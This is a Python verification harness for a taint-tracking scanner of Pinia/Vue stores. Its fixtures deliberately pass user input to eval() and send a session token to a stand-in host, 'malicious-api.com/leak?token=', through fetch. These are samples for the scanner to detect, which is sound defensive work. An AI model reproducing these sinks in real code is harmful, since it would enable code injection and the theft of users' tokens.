import os
import shutil
import sys
from pinia_sast import PiniaSASTEngine, TaintValue, build_cfg, get_parameter_name

def find_nodes_by_type(node, target_type):
    results = []
    if node.type == target_type:
        results.append(node)
    for child in node.children:
        results.extend(find_nodes_by_type(child, target_type))
    return results



def run_ast_injection_test():
    print("\n[STEP 1] Executing low-level AST injection verification test...")
    engine = PiniaSASTEngine()

    # Vulnerable target source mirroring precise Pinia option object layouts
    mock_source = b"""
    export const useAuthStore = defineStore('auth', {
        state: () => ({
            rawInput: '',
            savedSession: ''
        }),
        getters: {
            computedToken(state) {
                return state.rawInput;
            }
        },
        actions: {
            login(userInput) {
                this.savedSession = this.computedToken;
            }
        }
    })
    """

    # Parse and generate true concrete AST graph mapping structures
    tree = engine.parser.parse(mock_source)
    root = tree.root_node

    # Extract methods dynamically
    methods = find_nodes_by_type(root, "method_definition")
    assert len(methods) >= 2, "Failed to isolate structurally expected store methods."

    # Locate getter and action by their names
    getter_node = None
    action_node = None
    for m in methods:
        name_node = m.child_by_field_name("name")
        if name_node:
            name_str = mock_source[name_node.start_byte:name_node.end_byte].decode("utf-8")
            if name_str == "computedToken":
                getter_node = m
            elif name_str == "login":
                action_node = m

    assert getter_node is not None, "Failed to isolate computedToken getter node."
    assert action_node is not None, "Failed to isolate login action node."

    getter_body = getter_node.child_by_field_name("body")
    action_body = action_node.child_by_field_name("body")

    # Seed initial heap taint values to evaluate execution paths
    # We establish that 'rawInput' holds user-controlled tainted data
    engine.store_heap["auth"]["rawInput"] = TaintValue(tainted=True, sources={"rawInput"})
    engine.store_heap["auth"]["savedSession"] = TaintValue(tainted=False, sources=set())

    # Extract parameters
    state_param = get_parameter_name(getter_node.child_by_field_name("parameters"), mock_source)
    param_name = get_parameter_name(action_node.child_by_field_name("parameters"), mock_source)

    # Feed discovered AST node boundaries into registries
    engine.getter_registry["auth"]["computedToken"] = (getter_body, state_param, mock_source, "mock_auth.ts")
    engine.action_registry["auth"]["login"] = (action_body, param_name, mock_source, "mock_auth.ts")

    print(f"DEBUG: state_param='{state_param}' (type: {type(state_param)})")
    print(f"DEBUG: param_name='{param_name}' (type: {type(param_name)})")

    # Run solver iterations manually to inspect data flow
    print("[*] Executing analysis lifecycle fixpoint loops...")
    
    max_iter = 5
    for iteration in range(max_iter):
        snapshot = {sid: {k: TaintValue(v.tainted, set(v.sources)) for k, v in heap.items()} 
                    for sid, heap in engine.store_heap.items()}
        
        # Evaluate all pure getters
        for store_id, getters in engine.getter_registry.items():
            for g_name in getters:
                val = engine._evaluate_pure_getter(store_id, g_name)
                engine.getter_iteration_cache[store_id][g_name] = val
                print(f"DEBUG Iter {iteration}: Getter {store_id}.{g_name} evaluated to {val}")
        
        # Solve actions
        for store_id, actions in engine.action_registry.items():
            for name, (body, param, source_bytes, file_path) in actions.items():
                engine._analyze_action(body, param, source_bytes, store_id, name, line_offset=0, file_path=file_path)
                print(f"DEBUG Iter {iteration}: Store Heap {store_id} is: {dict(engine.store_heap[store_id])}")
        
        # Convergence check
        converged = True
        for sid, old_heap in snapshot.items():
            curr = engine.store_heap[sid]
            for k in set(old_heap) | set(curr):
                if not old_heap.get(k, TaintValue(False)).leq(curr.get(k, TaintValue(False))):
                    converged = False
                    break
        if converged:
            break

    # Assert and Verify System Soundness
    auth_heap = engine.store_heap["auth"]
    session_taint = auth_heap.get("savedSession", TaintValue(False))

    print("\n================== VERIFICATION REPORT ==================")
    print(f"[*] 'rawInput' Taint Signature:     {auth_heap.get('rawInput')}")
    print(f"[*] 'savedSession' Taint Signature:  {session_taint}")
    print("=========================================================")

    if session_taint.tainted and "rawInput" in session_taint.sources:
        print("[OK] SUCCESS: Soundness validation passed. Cross-context data lineage verified.")
        return True
    else:
        print("[FAIL] FAILURE: Fixpoint update flow dropped structural tracking properties.")
        return False


def run_e2e_directory_test():
    print("\n[STEP 2] Executing end-to-end directory scanning test...")
    
    # Create a temporary directory containing vulnerable Pinia files
    temp_dir = os.path.join(os.path.dirname(__file__), "temp_test_src")
    if os.path.exists(temp_dir):
        shutil.rmtree(temp_dir)
    os.makedirs(temp_dir, exist_ok=True)
    
    # 1. Option API Vue SFC with sensitive innerHTML sink
    vulnerable_option_sfc = b"""
    <template>
      <div>Vulnerable App</div>
    </template>
    
    <script>
    import { defineStore } from 'pinia';
    
    export const useSessionStore = defineStore('session', {
        state: () => ({
            inputToken: '',
            renderedOutput: ''
        }),
        actions: {
            updateOutput(userInput) {
                // Taint propagate from input param into renderedOutput state
                this.renderedOutput = userInput;
                // Pass tainted content into eval sink!
                eval(this.renderedOutput);
            }
        }
    });
    </script>
    """
    
    # 2. Setup API TS Store with fetch SSRF/leakage sink
    vulnerable_setup_ts = b"""
    import { defineStore } from 'pinia';
    import { ref, computed } from 'vue';
    
    export const useAuthStore = defineStore('auth', () => {
        const rawInput = ref('');
        const savedSession = ref('');
        
        const computedToken = computed(() => {
            return rawInput.value;
        });
        
        function login(userInput) {
            savedSession.value = computedToken.value;
            // Leak to SSRF fetch sink!
            fetch("https://malicious-api.com/leak?token=" + savedSession.value);
        }
        
        return {
            rawInput,
            savedSession,
            computedToken,
            login
        };
    });
    """
    
    with open(os.path.join(temp_dir, "OptionStore.vue"), "wb") as f:
        f.write(vulnerable_option_sfc)
        
    with open(os.path.join(temp_dir, "SetupStore.ts"), "wb") as f:
        f.write(vulnerable_setup_ts)
        
    engine = PiniaSASTEngine()
    
    # Pre-seed dynamic state taints to trigger vulnerability flow checks
    engine.store_heap["session"]["inputToken"] = TaintValue(True, {"userInput"})
    engine.store_heap["auth"]["rawInput"] = TaintValue(True, {"rawInput"})
    
    findings = engine.scan(temp_dir)
    
    print(f"\n[*] Scan discovered {len(findings)} vulnerability findings:")
    for idx, f in enumerate(findings, 1):
        print(f"    [{idx}] {f['severity']} | {f['store_id']}.{f['action_name']} | Line {f['line']} | {f['title']}")
        
    # Cleanup temp directory
    shutil.rmtree(temp_dir)
    
    if len(findings) >= 2:
        print("[OK] SUCCESS: Directory scanning E2E test passed successfully.")
        return True
    else:
        print("[FAIL] FAILURE: Scanned stores but failed to flag all expected security sinks.")
        return False


def main():
    ast_ok = run_ast_injection_test()
    e2e_ok = run_e2e_directory_test()
    
    if ast_ok and e2e_ok:
        print("\n[OK] ALL VERIFICATION HARNESS TESTS PASSED SUCCESSFULLY! SOUNDNESS IS SOLID.")
        sys.exit(0)
    else:
        print("\n[FAIL] SOME VERIFICATION HARNESS TESTS FAILED. CHECK THE LOG DETAILS ABOVE.")
        sys.exit(1)


if __name__ == "__main__":
    main()
